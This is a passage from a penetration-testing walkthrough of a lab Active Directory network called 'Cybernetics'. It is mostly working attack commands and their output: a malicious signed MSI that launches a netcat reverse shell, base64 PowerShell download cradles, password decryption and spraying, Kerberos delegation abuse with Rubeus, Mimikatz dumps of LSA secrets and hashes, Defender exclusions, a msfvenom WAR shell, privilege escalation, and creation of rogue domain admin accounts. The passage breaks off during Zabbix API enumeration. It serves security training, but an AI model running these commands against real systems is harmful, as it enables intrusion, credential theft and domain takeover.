      AHQAKQAuAGQAbwB3AG4AbABvAGEAZABzAHQAcgBpAG4AZwAoACcAaAB0AHQAcAA6AC8ALwAxADcA
      MgAuADEANgAuADEAOQA4AC4AMQAzADAAOgA4ADAALwBhACcAKQApAA==' -->
 25            <CustomAction
 26                 Id           ="a_system_shell"
 27                 Directory    ="TARGETDIR"
 28                 ExeCommand   ='c:\windows\tasks\nc.exe 10.10.14.10 443 -e
      c:\windows\system32\cmd.exe'
 29                 Return       ="asyncNoWait"
 30                 Execute      ="deferred"
 31                 Impersonate ="no"
 32            />
 33
 34   <!-- Attempt to execute nonexistant program, which causes installer to fail,
      so example.msi won't be registered as an installed program -->
 35            <CustomAction
 36                 Id           ="z_gonna_fail"
 37                 Directory    ="TARGETDIR"
 38                 ExeCommand   ='C:\asdfasdfasdf.exe'
 39                 Return       ="check"
 40                 Execute      ="deferred"
 41                 Impersonate ="no"
 42            />
 43
 44      <InstallExecuteSequence>
 45            <Custom Action="a_system_shell" After="InstallInitialize" />
 46            <Custom Action="z_gonna_fail" Before="InstallFinalize" />
 47      </InstallExecuteSequence>
 48
 49      </Product>
 50   </Wix>
 51




Then build it:


 1    cd "C:\Program Files (x86)\WiX Toolset v3.11\bin"
 2    .\candle.exe "C:\Users\mez0\Desktop\cybernetics\mez0.wix"
 3    .\light.exe "mez0.wixobj"




This should produce:

## Page 72

1   -a----       26/05/2020     17:22             32768 mez0.msi




Now, with the files obtained from the DevOps share, get the password:



 1   $username = "Username"
 2   $GetKey = Get-Content "C:\users\thalpius\downloads\key.aes"
 3   $EncryptedPasswordFile = "C:\users\thalpius\downloads\secrets.aes"
 4   $SecureStringPassword = Get-Content -Path $EncryptedPasswordFile | ConvertTo-
     SecureString -Key $GetKey
 5   $Credential = New-Object -TypeName System.Management.Automation.PSCredential
     -ArgumentList $username,$SecureStringPassword
 6   $Credential.GetNetworkCredential().Password




This becomes:


 1   to7oxaith2Vie9




After spraying this across the domain:


 1     Total users found: 79
 2       Robert.Ortiz is using password to7oxaith2Vie9
 3     Total users found with given password: 1




On a NEW MACHINE, I readded the certs and enrolled. Then, requested a
CyberSigning cert on behalf of Robert.Ortiz :

## Page 73

With that, get the thumbprint by Double Clicking the cert and going to details :

## Page 74

then sign it:


 1   $cert = Get-ChildItem
     Cert:\CurrentUser\My\42b679f2e874fd896a12548a5d580be35527ebd6
 2   Set-AuthenticodeSignature -Certificate $cert -FilePath .\mez0.msi




If this worked, PowerShell should spit out:


 1   SignerCertificate                          Status
          Path
 2   -----------------                          ------
          ----
 3   42B679F2E874FD896A12548A5D580BE35527EBD6   Valid
         mez0.msi




This should add a signature to the msi :




 1   msiexec /quiet /qn /i C:\Windows\Tasks\mez0.msi




And a shell:

## Page 75

1   PS C:\Users\mez0\Desktop\cybernetics> .\nc64.exe -nvlp 443
 2   listening on [any] 443 ...
 3   connect to [10.10.14.10] from (UNKNOWN) [10.10.110.250] 32576
 4   Microsoft Windows [Version 10.0.18362.720]
 5   (c) 2019 Microsoft Corporation. All rights reserved.
 6
 7   C:\>whoami
 8   whoami
 9   nt authority\system




Flag Hunting!

Found here:


 1   type "C:\Program Files\WindowsPowerShell\Modules\Invoke-OpenEmail\Invoke-
     OpenEmail.psm1"




 1   if ($Mail.Subject -like "*flag*") {
 2         Write-Host -ForegroundColor Magenta "[+] Replying with lab Flag"
 3         $Reply = $mail.Reply()
 4         $Reply.Subject = "You can't phish me!"
 5         $Reply.Body = "Cyb3rN3t1C5{Y0u_C@nt_Ph!`$h_M3}"
 6         $Reply.Send()




Based on the name of my missing one, The art of writing descriptions . I went
hunting:


 1   .\sharpview.exe Get-DomainUser -Domain core.cyber.local |findstr description




Which resulted in:


 1   description                      : Built-in account for administering the
     computer/domain
 2   description                      : Built-in account for guest access to the
     computer/domain
 3   description                      : A user account managed by the system.
 4   description                      : Key Distribution Center Service Account
 5   description                      : v765#QLm^8
     #Cyb3rN3t1C5{Cr3d$_!n_De$cr!pti0ns}

## Page 76

And another:


 1   C:\Users\Administrator\flag.txt
 2   Cyb3rN3t1C5{D3vOP$_C0d3_S!gning}




In the devops share:


 1   net use H: \\cyfs.cyber.local\devops to7oxaith2Vie9 /user:Robert.Ortiz
 2   cd H:\
 3   H:\>type flag.txt
 4   type flag.txt
 5   Cyb3rN3t1C5{D3vOP$_S3cure_Cr3d$}




 Moving to corewkt002


There is an unintended way to do this.



Unintended

Okay, so, this bit I dont understand at all. I had a hint from the next flag: Not
again Steven!   and speaking to other people. I came up with this:


 1   .\Rubeus45.exe tgtdeleg
 2   .\Rubeus45.exe s4u /ticket:<ticket> /impersonateuser:administrator
     /msdsspn:cifs/COREWKT002.core.cyber.local /altservice:cifs,host,ldap,http
     /ptt
 3   $session = new-pssession -computername corewkt002
 4   invoke-command $session {whoami}
 5   invoke-command $session {powershell -NoP -NonI -c Invoke-WebRequest -Uri
     'http://10.10.14.10/shelly.exe' -OutFile 'c:\\Windows\\Tasks\\shelly.exe'}
 6   invoke-command $session {cd 'c:\\Windows\\Tasks'; .\shelly.exe 10.10.14.10
     80}




This was not intended. As SYSTEM adopts the machines AD properties, this
worked. But it is not intended.

Doing all this should return a shell:

## Page 77

Intended

The intended route, from Thalpius:

 1. To get access to this server you need to be ilene.rasch since that user has
      ExtendedProperties    permission on object corewk002 (found in BloodHound ).
     With this user account you can set ResourceBasedConstrainedDelegation for
      corewkt001   which you have SYSTEM privileges during an other attack. The
     command to use is:


 1       import-module c:\windows\tasks\adm.dll -Verbose
 2       set-adcomputer corewkt002 -PrincipalsAllowedToDelegateToAccount (get-
         adcomputer corewkt001)




The adm.dll is this: https://github.com/samratashok/ADModule?files=1

Microsoft explains the property PrincipalsAllowedToDelegateToAccount quiet well:



     “
     This attribute is used for access checks to determine if a requestor has
     permission to act on the behalf of other identities to services running as this
     account.

## Page 78

2. Now the requestor is corewkt001 and you can impersonate any user to access
     the machine. This can be done using the following commands:


 1    ./Rubeus45.exe tgtdeleg
 2    ./Rubeus45.exe s4u /ticket:<ticket> /impersonateuser:administrator
      /msdsspn:cifs/COREWKT002.core.cyber.local /altservice:cifs,host,ldap,http
      /ptt




 3. Once you impersonate the user administrator you can use the following
     commands to connect to corewkt002 :


 1    $session = new-pssession -computername corewkt002.core.cyber.local
 2    invoke-command $session {powershell -NoP -NonI -c Invoke-WebRequest -Uri
      'http://10.10.14.10/nc64.exe' -OutFile 'c:\\Windows\\Temp\\nc64.exe'}
 3    invoke-command $session {cd 'c:\\Windows\\Temp'; .\nc64.exe 10.10.14.10 80}




Post exploitation of corewkt002

First off, flag:


 1    type \\COREWKT002.core.cyber.local\c$\Users\Administrator\flag.txt
 2    Cyb3rN3t1C5{CR3@t0rS!D}




Theres only other one user here:


 1    Mode                LastWriteTime         Length Name
 2    ----                -------------         ------ ----
 3    d-----        2/17/2020   9:52 AM                Administrator
 4    d-----        3/26/2020   4:43 PM                Administrator.core
 5    d-----       11/19/2019   6:57 PM                defaultuser0
 6    d-r---       11/19/2019   6:38 PM                Public
 7    d-----        1/10/2020   6:31 PM                Steven.Sanchez




As the flag is blaming steven for something, and the next flag is Curiosity
killed the cat , I'm going for mimikatz.


Disabling defender and running Mimikatz:

## Page 79

1    token::elevate
 2    lsadump::secrets




Gives:


 1    Domain : COREWKT002
 2    SysKey : 5dd8c2773925b89651e9f48ebdf8d46c
 3
 4    Local name : COREWKT002 ( S-1-5-21-2266124114-256719172-1478668774 )
 5    Domain name : core ( S-1-5-21-1559563558-3652093953-1250159885 )
 6    Domain FQDN : core.cyber.local
 7
 8    Policy subsystem is : 1.18
 9    LSA Key(s) : 1, default {d41a4f61-828e-cd3f-4165-8f0a0473a25e}
 10      [00] {d41a4f61-828e-cd3f-4165-8f0a0473a25e}
      c5f66ce25a07afd2155b7692bb7751266906233b3e1d3e674154dd9d580d0347
 11
 12   Secret   : $MACHINE.ACC
 13   cur/text: 0DlRYa42*7Ao)_#=FiBaj#NMD0M5;TUSB,h#
      [:]nk,+a/u=eTVex"Kmn"WTz0d*,l"r9wetIka%lej(6jSWbJJu*VlhJW[bCX
      .T^/a;WxB9D;^9HbQgu^wn
 14       NTLM:99f7ed190a27e3963249b3e0e14c3194
 15       SHA1:69bd6440eb8dc905ffd4f6c382968f284489e787
 16   old/text: 0DlRYa42*7Ao)_#=FiBaj#NMD0M5;TUSB,h#
      [:]nk,+a/u=eTVex"Kmn"WTz0d*,l"r9wetIka%lej(6jSWbJJu*VlhJW[bCX
      .T^/a;WxB9D;^9HbQgu^wn
 17       NTLM:99f7ed190a27e3963249b3e0e14c3194
 18       SHA1:69bd6440eb8dc905ffd4f6c382968f284489e787
 19
 20   Secret   : CachedDefaultPassword
 21   old/text: 6IVx7cxECM6m57WVjrqfH1gvluKnvN
 22
 23   Secret   : DefaultPassword
 24   cur/text: zui4uaS8oeng
 25
 26   Secret   : DPAPI_SYSTEM
 27   cur/hex : 01 00 00 00 c7 08 b2 c2 2b 9d 99 fe 1d f2 1b e6 12 73 a4 5c 24 69
      7a 7b b0 3c 0b 3c 78 22 8e 71 77 a9 f7 90 f4 cf 26 85 e3 ca 53 77
 28       full:
      c708b2c22b9d99fe1df21be61273a45c24697a7bb03c0b3c78228e7177a9f790f4cf2685e3ca
      5377
 29       m/u : c708b2c22b9d99fe1df21be61273a45c24697a7b /
      b03c0b3c78228e7177a9f790f4cf2685e3ca5377
 30   old/hex : 01 00 00 00 ad 98 bd 6f 32 c9 e8 09 92 8b ec 7d 9b 65 9b 95 f1 58
      90 03 d2 db 45 8e 06 ce c0 dc 20 eb 30 ce 3a 77 93 fd b7 04 f3 4c
 31       full:
      ad98bd6f32c9e809928bec7d9b659b95f1589003d2db458e06cec0dc20eb30ce3a7793fdb704
      f34c

## Page 80

32         m/u : ad98bd6f32c9e809928bec7d9b659b95f1589003 /
      d2db458e06cec0dc20eb30ce3a7793fdb704f34c
 33
 34   Secret   : NL$KM
 35   cur/hex : 80 91 df 97 05 38 6d 30 b4 20 36 d9 6a 8c 86 cc 3f fe e9 74 35 a5
      25 41 f9 81 96 f6 50 2f 05 81 e5 e7 e2 9d c6 ef 5e 85 73 cc c8 87 cb 1d ce
      a0 6a d1 02 ac 23 5c fc 55 00 7d a7 6d 4e 95 09 1b
 36   old/hex : 80 91 df 97 05 38 6d 30 b4 20 36 d9 6a 8c 86 cc 3f fe e9 74 35 a5
      25 41 f9 81 96 f6 50 2f 05 81 e5 e7 e2 9d c6 ef 5e 85 73 cc c8 87 cb 1d ce
      a0 6a d1 02 ac 23 5c fc 55 00 7d a7 6d 4e 95 09 1b




LSA Secrets can be seen more in detail here.

Spraying these give:


 1    CORE\steven.sanchez:zui4uaS8oeng




 Moving to corewebtw


To find steven can access, due to the name of the next flag containing cat , we
found a server:


  1   PS C:\Windows\Tasks> .\scan.exe 10.9.15.12 0-65535
  2   .\scan.exe 10.9.15.12 0-65535
  3   [!]      Starting Port: 0
  4   [!]      Final Port: 65535
  5
  6   [+]      10.9.15.12 is alive!
  7   [+]      10.9.15.12:135   Open
  8   [+]      10.9.15.12:445   Open
  9   [+]      10.9.15.12:3389 Open
 10   [+]      10.9.15.12:5985 Open
 11   [+]      10.9.15.12:8009 Open
 12   [+]      10.9.15.12:8080 Open
 13   [+]      10.9.15.12:47001          Open
 14   [+]      10.9.15.12:49691          Open
 15   [+]      10.9.15.12:49692          Open
 16   [+]      10.9.15.12:49664          Open
 17   [+]      10.9.15.12:49665          Open
 18   [+]      10.9.15.12:49667          Open
 19   [+]      10.9.15.12:49668          Open
 20   [+]      10.9.15.12:49669          Open
 21   PS C:\Windows\Tasks>

## Page 81

Connecting to the server:


 1   $username = 'CORE\steven.sanchez'
 2   $password = 'zui4uaS8oeng'
 3   $securePassword = ConvertTo-SecureString $password -AsPlainText -Force
 4   $credential = New-Object System.Management.Automation.PSCredential $username,
     $securePassword
 5   Invoke-Command -ComputerName corewebtw.core.cyber.local -Credential
     $credential -ScriptBlock {cmd /c "powershell -exec bypass (wget
     http://10.10.14.10/nc64.exe -outfile nc64.exe)"}
 6   Invoke-Command -ComputerName corewebtw.core.cyber.local -Credential
     $credential -ScriptBlock {cmd /c "nc64.exe 10.10.14.10 443 -e cmd.exe"}




Then, as this is Tomcat server:


 1   c:\Tomcat\webapps




This can be exploited by uploading a .war file into the Tomcat Directory and
restarting the service.

 1. Build the payload:


 1   msfvenom -p java/jsp_shell_reverse_tcp LHOST=10.10.14.7 LPORT=443 -f war -o
     reverseshell.war




 2. Get it on the server:


 1   powershell.exe -c invoke-webrequest -uri http://10.10.14.10/mez0.war -outfile
     c:\Tomcat\webapps\mez0.war




 3. Listen, and then trigger:


 1   .\nc64.exe -nvlp 443
 2   powershell.exe -c invoke-webrequest -uri http://10.9.15.12:8080/mez0




Now, a shell as nt authority\network service should happen.

The Priv Esc here is easy:

## Page 82

1      SeImpersonatePrivilege          Impersonate a client after authentication
        Enabled




Using Placky's binary, a shell was easy:


  1     PS C:\Windows\Tasks> ./rottenspuds.exe -spawn_shell cmd
  2     ./rottenspuds.exe -spawn_shell cmd
  3     Starting DCERPC NTLM Relay...
  4     GOT TYPE1 MESSAGE TOKEN-RELAY!
  5     GOT TYPE2 MESSAGE (CHALLENGE) from RPCs
  6     GOT TYPE3 MESSAGE (AUTH) TOKEN-RELAY
  7     You are now: SYSTEM
  8     Executed:
  9     Process Created Successfully
 10     Will Kill Calling Process
 11     Microsoft Windows [Version 10.0.14393]
 12     (c) 2016 Microsoft Corporation. All rights reserved.
 13     C:\>
 14     C:\Windows\Tasks>whoami
 15     whoami
 16     nt authority\system




Flag:


 1      type c:\Users\Administrator\flag.txt
 2      Cyb3rN3t1C5{T0mc@t_W3b@pp$}




The next flag:


 1       The parent knows best




Setting an Exclusion:


 1      Add-MpPreference -ExclusionPath c:\windows\tasks




Nothing else was found here.

Although, it was noted that this host, and cymx had unconstrained delegation.

## Page 83

Moving to cymx


Open two sessions on the current host, corewkt002 , and run these commands:



 1   .\Rubeus45.exe monitor /interval:5




And in another session:


 1   .\Spools.exe cybmxcyber.local corewebtw.core.cyber.local




The server should respond with a massive ticket, which can be added to klist :


 1   .\Rubeus45.exe tgt /ticket:<base64>




Now, set an exclusion to get around av:


 1   C:\Windows\SysNative\WindowsPowerShell\v1.0\powershell.exe
 2   Add-MpPreference -ExclusionPath "C:\windows\tasks"
 3   Invoke-WebRequest -Uri http://10.10.14.10/mimikatz.exe -outfile mimikatz.exe




Within, run mimikatz:


 1   token::elevate
 2   lsadump::secrets




This should give:


 1   Secret : DefaultPassword
 2   cur/text: 0@39Xs!X5$




Spraying these creds with Thalpius's script :

## Page 84

1    Starting password spray...
 2     Total users found: 79
 3       John.Braud is using password 0@39Xs!X5$
 4     Total users found with given password: 1
 5    Password spray completed successfully...




Interestingly, I dont have this guy in BloodHound .

So, I'm going to authenticate as him and grab data from cyber.local :


  1   PS C:\Windows\Tasks>
      ([System.DirectoryServices.ActiveDirectory.Domain]::GetCurrentDomain())
  2
  3
  4   Forest                   : cyber.local
  5   DomainControllers        :
  6   Children                 :
  7   DomainMode               : Unknown
  8   DomainModeLevel          : 7
  9   Parent                   :
 10   PdcRoleOwner             :
 11   RidRoleOwner             :
 12   InfrastructureRoleOwner :
 13   Name                     : cyber.local
 14
 15
 16
 17   PS C:\Windows\Tasks>




This verifies that I am on cyber.local .

Nevermind that. Hes a DA:

## Page 85

Owning CYBER.LOCAL


 1      $username = "cyber\john.braud"
 2      $password = "0@39Xs!X5$"
 3      $securePassword = ConvertTo-SecureString $password -AsPlainText -Force
 4      $credential = New-Object System.Management.Automation.PSCredential $username,
        $securePassword
 5      $session = new-pssession -computername cydc.cyber.local -credential
        $credential




And then:


 1      invoke-command $session {powershell -NoP -NonI -c Invoke-WebRequest -Uri
        'http://10.10.14.10/nc64.exe' -OutFile 'c:\\Windows\\Temp\\nc64.exe'}
 2      invoke-command $session {c:\\windows\\temp\\nc64.exe 10.10.14.10 80 -e
        cmd.exe}




Flag:

## Page 86

1   Cyb3rN3t1C5{P@r3nt_D0ma!n_T@ke0v3r}




 Owning CORE.CYBER.LOCAL


Because I am DA on the parent, the child can also be owned by adding myself to
the Enterprise Admin Group:


 1   net user mez0 mez0mez0! /add /domain
 2   net group "Domain Admins" mez0 /add /domain
 3   net group "Enterprise Admins" mez0 /add /domain




Now jumping to coredc.core.cyber.local :


 1   Cyb3rN3t1C5{Ch!ld_D0ma!n_T@ke0v3r}




                                 The Last Domain

The quickest way to get here is to phish, and disconnect the vpn, and switch to
linux. Then, startup cobalt and make sure amsi.ps1 and /a are hosted. Then,
upgrade shell:


 1   powershell -c invoke-webrequest -uri http://10.10.14.10/nc64.exe -outfile
     c:\windows\tasks\nc64.exe
 2   powershell -c Start-Process -FilePath "C:\windows\tasks\nc64.exe" -
     ArgumentList '-nv 10.10.14.10 80 -e cmd.exe'




Get a cobalt session:


 1   powershell -c invoke-webrequest -uri http://10.10.14.10:443/artifact.exe -
     outfile c:\windows\tasks\artifact.exe
 2   powershell -c Start-Process -NoNewWindow -FilePath
     "C:\windows\tasks\artifact.exe"




Finally, spawn a shell via netcat from within cobalt:

## Page 87

1   $username = "cyber\john.braud"
 2   $password = "0@39Xs!X5$"
 3   $securePassword = ConvertTo-SecureString $password -AsPlainText -Force
 4   $credential = New-Object System.Management.Automation.PSCredential $username,
     $securePassword
 5   $session = new-pssession -computername cydc.cyber.local -credential
     $credential
 6   invoke-command $session {powershell.exe -nop -encodedcommand
     SQBFAFgAIAAoACgAbgBlAHcALQBvAGIAagBlAGMAdAAgAG4AZQB0AC4AdwBlAGIAYwBsAGkAZQBuA
     HQAKQAuAGQAbwB3AG4AbABvAGEAZABzAHQAcgBpAG4AZwAoACcAaAB0AHQAcAA6AC8ALwAxADAALg
     AxADAALgAxADQALgAxADAAOgA0ADQAMwAvAGEAbQBzAGkALgBwAHMAMQAnACkAKQA=}




This will spawn a new session as john.braud . Then add a DA:


 1   shell net user mez0 mez0mez0123! /add /domain
 2   shell net group "Domain Admins" mez0 /add /domain
 3   shell net group "Enterprise Admins" mez0 /add /domain




 Finding an entry to d3v


The last hosts:


 1   D3WEBVW.d3v.local - 10.9.30.13
 2   D3WKT001.d3v.local - 10.9.30.200
 3   D3WEBJW.d3v.local - 10.9.30.12
 4   D3WEBAL.d3v.local - ?
 5   D3DC.d3v.local - 10.9.30.10




To verify this, I'm going to run portaloo.exe across 10.9.30.1-255 .

First, use this to manage shells:


 1   powershell -c Start-Process -FilePath "C:\windows\tasks\nc.exe" -ArgumentList
     '-nv 10.10.14.10 80 -e cmd.exe'




Then:


 1   powershell -c Start-Process -FilePath C:\windows\tasks\nc.exe -ArgumentList
     '-nv 10.10.14.10 443 -e cmd.exe'

## Page 88

Run it:


 1    .\portaloo45.exe 10.9.30.1-255




Sorting the output down to its hosts:


 1    10.9.30.1
 2    10.9.30.10
 3    10.9.30.11
 4    10.9.30.12
 5    10.9.30.13
 6    10.9.30.200




The IP and ports:


  1   10.9.30.1:22
  2   10.9.30.11:22
  3   10.9.30.12:445
  4   10.9.30.12:443
  5   10.9.30.1:53
  6   10.9.30.10:389
  7   10.9.30.1:80
  8   10.9.30.13:135
  9   10.9.30.12:3389
 10   10.9.30.12:135
 11   10.9.30.12:5985
 12   10.9.30.10:53
 13   10.9.30.13:445
 14   10.9.30.10:445
 15   10.9.30.10:464
 16   10.9.30.10:636
 17   10.9.30.10:135
 18   10.9.30.10:3389
 19   10.9.30.10:88
 20   10.9.30.10:5985
 21   10.9.30.13:3389
 22   10.9.30.13:5985
 23   10.9.30.200:135
 24   10.9.30.200:445
 25   10.9.30.200:5985
 26   10.9.30.200:3389




Nothing out of the ordinary, some ssh and rdp though.

## Page 89

Scanning for apps:


 1    .\portaloo45.exe
      10.9.30.1,10.9.30.10,10.9.30.11,10.9.30.12,10.9.30.13,10.9.30.200
      80,443,8080,8443,8834,8000,8140




Only 10.9.30.12:443 came back.

Nothing was found. However, I did notice I missed 10.9.10.16.



Zabbix

  1   # proxychains curl -I http://10.9.10.16/zabbix/
  2   ProxyChains-3.1 (http://proxychains.sf.net)
  3   curl: /usr/local/lib/libcurl.so.4: no version information available
      (required by curl)
  4   |S-chain|-<>-127.0.0.1:13005-<><>-10.9.10.16:80-<><>-OK
  5   HTTP/1.1 200 OK
  6   Date: Tue, 09 Jun 2020 19:25:29 GMT
  7   Server: Apache/2.4.29 (Ubuntu)
  8   Set-Cookie: zbx_sessionid=c34e0ed29b869476e27699605cc44264; HttpOnly
  9   Set-Cookie: PHPSESSID=smolqvc3epfsn8pf87c2th93bj; path=/zabbix/; HttpOnly
 10   Expires: Thu, 19 Nov 1981 08:52:00 GMT
 11   Cache-Control: no-store, no-cache, must-revalidate
 12   Pragma: no-cache
 13   X-Content-Type-Options: nosniff
 14   X-XSS-Protection: 1; mode=block
 15   X-Frame-Options: SAMEORIGIN
 16   Content-Type: text/html; charset=UTF-8




After some time, I found that the credentials were:


 1    zabapi:Zabbix

## Page 90

Despite it saying disabled , this is actually a good message and means api
access is allowed. This exploit should work: https://www.exploit-db.com/exploits/3
9937

Heres what I learnt from the API.

      Theres one user:


 1     proxychains curl -s http://10.9.10.16/zabbix/api_jsonrpc.php -H "Content-
       Type: application/json-rpc" -d '{"jsonrpc":"2.0",
       "method":"user.get","params":
       {"output":"extend"},"auth":"e1a7d0378472f808ede17107f09bcde3", "id":1}'




  1    {
  2        "jsonrpc": "2.0",
  3        "result": [
  4        {
  5            "userid": "3",
  6            "alias": "zabapi",
  7            "name": "",
  8            "surname": "",
  9            "url": "",

## Page 91

10              "autologin": "0",
11              "autologout": "0",
12              "lang": "en_US",
13              "refresh": "30",
14              "type": "2",
15              "theme": "default",
16              "attempt_failed": "0",
17              "attempt_ip": "10.9.10.10",
18              "attempt_clock": "1591730176",
19              "rows_per_page": "50"
20        }],
21        "id": 1
22    }




     Two groups:


1     proxychains curl -s http://10.9.10.16/zabbix/api_jsonrpc.php -H "Content-
      Type: application/json-rpc" -d '{"jsonrpc":"2.0",
      "method":"usergroup.get","params":
      {"output":"extend"},"auth":"e1a7d0378472f808ede17107f09bcde3", "id":1}'




1     {
2         "jsonrpc": "2.0",
3         "result": [
4         {
5               "usrgrpid": "12",
6               "name": "No access to the frontend",
7               "gui_access": "2",
8               "users_status": "0",
9               "debug_mode": "0"
10        },
11        {
12              "usrgrpid": "16",
13              "name": "API Users",
14              "gui_access": "2",
15              "users_status": "0",
16              "debug_mode": "0"
17        }],
18        "id": 1
19    }




     Two hosts:

## Page 92

1    proxychains curl -s http://10.9.10.16/zabbix/api_jsonrpc.php -H "Content-
     Type: application/json-rpc" -d '{"jsonrpc":"2.0",
     "method":"host.get","params":{},"auth":"e1a7d0378472f808ede17107f09bcde3",
     "id":1}'




1    {
2        "jsonrpc": "2.0",
3        "result": [
4        {
5               "hostid": "10106",
6               "proxy_hostid": "0",
7               "host": "D3WKT001",
8               "status": "0",
9               "disable_until": "0",
10              "error": "",
11              "available": "1",
12              "errors_from": "0",
13              "lastaccess": "0",
14              "ipmi_authtype": "0",
15              "ipmi_privilege": "2",
16              "ipmi_username": "",
17              "ipmi_password": "",
18              "ipmi_disable_until": "0",
19              "ipmi_available": "0",
20              "snmp_disable_until": "0",
21              "snmp_available": "0",
22              "maintenanceid": "0",
23              "maintenance_status": "0",
24              "maintenance_type": "0",
25              "maintenance_from": "0",
26              "ipmi_errors_from": "0",
27              "snmp_errors_from": "0",
28              "ipmi_error": "",
29              "snmp_error": "",
30              "jmx_disable_until": "0",
31              "jmx_available": "0",
32              "jmx_errors_from": "0",
33              "jmx_error": "",
34              "name": "D3WKT001",
35              "flags": "0",
36              "templateid": "0",
37              "description": "",
38              "tls_connect": "1",
39              "tls_accept": "1",
40              "tls_issuer": "",
41              "tls_subject": "",
42              "tls_psk_identity": "",
43              "tls_psk": ""
44       },
45       {

## Page 93

46               "hostid": "10107",
47               "proxy_hostid": "0",
48               "host": "COREWKT002",
49               "status": "0",
50               "disable_until": "0",
51               "error": "",
52               "available": "1",
53               "errors_from": "0",
54               "lastaccess": "0",
55               "ipmi_authtype": "0",
56               "ipmi_privilege": "2",
57               "ipmi_username": "",
58               "ipmi_password": "",
59               "ipmi_disable_until": "0",
60               "ipmi_available": "0",
61               "snmp_disable_until": "0",
62               "snmp_available": "0",
63               "maintenanceid": "0",
64               "maintenance_status": "0",
65               "maintenance_type": "0",
66               "maintenance_from": "0",
67               "ipmi_errors_from": "0",
68               "snmp_errors_from": "0",
69               "ipmi_error": "",
70               "snmp_error": "",
71               "jmx_disable_until": "0",
72               "jmx_available": "0",
73               "jmx_errors_from": "0",
74               "jmx_error": "",
75               "name": "COREWKT002",
76               "flags": "0",
77               "templateid": "0",
78               "description": "",
79               "tls_connect": "1",
80               "tls_accept": "1",
81               "tls_issuer": "",
82               "tls_subject": "",
83               "tls_psk_identity": "",
84               "tls_psk": ""
85         }],
86         "id": 1
87     }




     One script:


1     proxychains curl -s http://10.9.10.16/zabbix/api_jsonrpc.php -H "Content-
      Type: application/json-rpc" -d '{"jsonrpc":"2.0",
      "method":"script.get","params":
      {"output":"extend"},"auth":"e1a7d0378472f808ede17107f09bcde3", "id":1}'

## Page 94

1      {
2          "jsonrpc": "2.0",
3          "result": [
4          {
5                "scriptid": "12",
6                "name": "zabbix",
7                "command": "echo hello",
8                "host_access": "3",
9                "usrgrpid": "0",
10               "groupid": "0",
11               "description": "",
12               "confirmation": "",
13               "type": "0",
14               "execute_on": "0"
15         }],
16         "id": 1
17     }




     I cant update a user:


1     proxychains curl -s http://10.9.10.16/zabbix/api_jsonrpc.php -H "Content-
      Type: application/json-rpc" -d '{"jsonrpc":"2.0",
      "method":"user.update","params":
      {"userid":"3","type":"3"},"auth":"e1a7d0378472f808ede17107f09bcde3", "id":1}'




1      {
2          "jsonrpc": "2.0",
3          "error":
4          {
5                "code": -32602,
6                "message": "Invalid params.",
7                "data": "You are not allowed to alter privileges for user
       \"zabapi\"."
8          },
9          "id": 1
10     }




     I cant create a user:

## Page 95

1     proxychains curl -s http://10.9.10.16/zabbix/api_jsonrpc.php -H "Content-
      Type: application/json-rpc" -d '{"jsonrpc": "2.0","method":
      "user.create","params":{"alias": "mez0","passwd":
      "mez0mez0123!","type":3,"usrgrps": [{"usrgrpid": "16"}],"user_medias":
      [{"mediatypeid": "1","sendto": "support@company.com","active": 0,"severity":
      63,"period": "1-7,00:00-24:00"}]},"auth":
      "e1a7d0378472f808ede17107f09bcde3","id": 1}'




1      {
2          "jsonrpc": "2.0",
3          "error":
4          {
5               "code": -32602,
6               "message": "Invalid params.",
7               "data": "You do not have permissions to create users."
8          },
9          "id": 1
10     }




     I cant create a script:


1     proxychains curl -s http://10.9.10.16/zabbix/api_jsonrpc.php -H "Content-
      Type: application/json-rpc" -d '{"jsonrpc": "2.0","method":
      "script.create","params": {"name": "mez0 test","command": "curl
      http://10.10.14.10","host_access":
      2,"type":0,"usrgrpid":12,"execute_on":0},"auth":
      "e1a7d0378472f808ede17107f09bcde3","id": 1}'




1      {
2          "jsonrpc": "2.0",
3          "error":
4          {
5               "code": -32500,
6               "message": "Application error.",
7               "data": "You do not have permission to perform this operation."
8          },
9          "id": 1
10     }




     I cant update a script:

## Page 96

1     proxychains curl -s http://10.9.10.16/zabbix/api_jsonrpc.php -H "Content-
       Type: application/json-rpc" -d '{"jsonrpc":"2.0",
       "method":"script.update","params":
       {"scriptid":"12","hostid":"10106"},"auth":"e1a7d0378472f808ede17107f09bcde3",
       "id":1}'




  1     {
  2         "jsonrpc": "2.0",
  3         "error":
  4         {
  5               "code": -32500,
  6               "message": "Application error.",
  7               "data": "You do not have permission to perform this operation."
  8         },
  9         "id": 1
 10     }




      But I cant execute the existing scripts: with id 12 :


 1     proxychains curl -s http://10.9.10.16/zabbix/api_jsonrpc.php -H "Content-
       Type: application/json-rpc" -d '{"jsonrpc":"2.0",
       "method":"script.execute","params":
       {"scriptid":"12","hostid":"10106"},"auth":"e1a7d0378472f808ede17107f09bcde3",
       "id":1}'




 1     {
 2          "jsonrpc": "2.0",
 3          "result":
 4          {
 5               "response": "success",
 6               "value": "hello"
 7          },
 8          "id": 1
 9     }




The script I can run is the one I mentioned earlier:


  1     {
  2         "jsonrpc": "2.0",
  3         "result": [
  4         {
  5               "scriptid": "12",
  6               "name": "zabbix",
  7               "command": "echo hello",

## Page 97

8               "host_access": "3",
  9               "usrgrpid": "0",
 10               "groupid": "0",
 11               "description": "",
 12               "confirmation": "",
 13               "type": "0",
 14               "execute_on": "0"
 15        }],
 16        "id": 1
 17   }




The thing I've probably missed here is a very specific combination.

Further enumation shows that a action can be created:


 1    proxychains curl -s http://10.9.10.16/zabbix/api_jsonrpc.php -H "Content-
      Type: application/json-rpc" -d '{"jsonrpc": "2.0","method":
      "action.create","params":{"name": "mez0 shell","eventsource": 0,"status":
      0,"esc_period": "60","filter":{"evaltype": 0,"conditions": [{"conditiontype":
      3,"operator": 0,"value": "mez0 shell"}]},"operations": [{"operationtype":
      1,"opcommand":{"command": "powershell -c invoke-webrequest -uri
      http://10.10.14.10","type": "0","execute_on": "0"},"opcommand_hst": [{"hostid
      ": "10106","opcommand_hstid ": "1","operationid": "1"}]}]},"auth":
      "f51a2b00ecc5539e731482d6facce321","id": 1}'




 1    {
 2        "jsonrpc": "2.0",
 3        "result":
 4        {
 5             "actionids": [13]
 6        },
 7        "id": 1
 8    }




I can get this:


 1    proxychains curl -s http://10.9.10.16/zabbix/api_jsonrpc.php -H "Content-
      Type: application/json-rpc" -d '{"jsonrpc":"2.0",
      "method":"action.get","params":
      {"output":"extend"},"auth":"f51a2b00ecc5539e731482d6facce321", "id":1}'




  1   {
  2        "jsonrpc": "2.0",
  3        "result": [

## Page 98

4         {
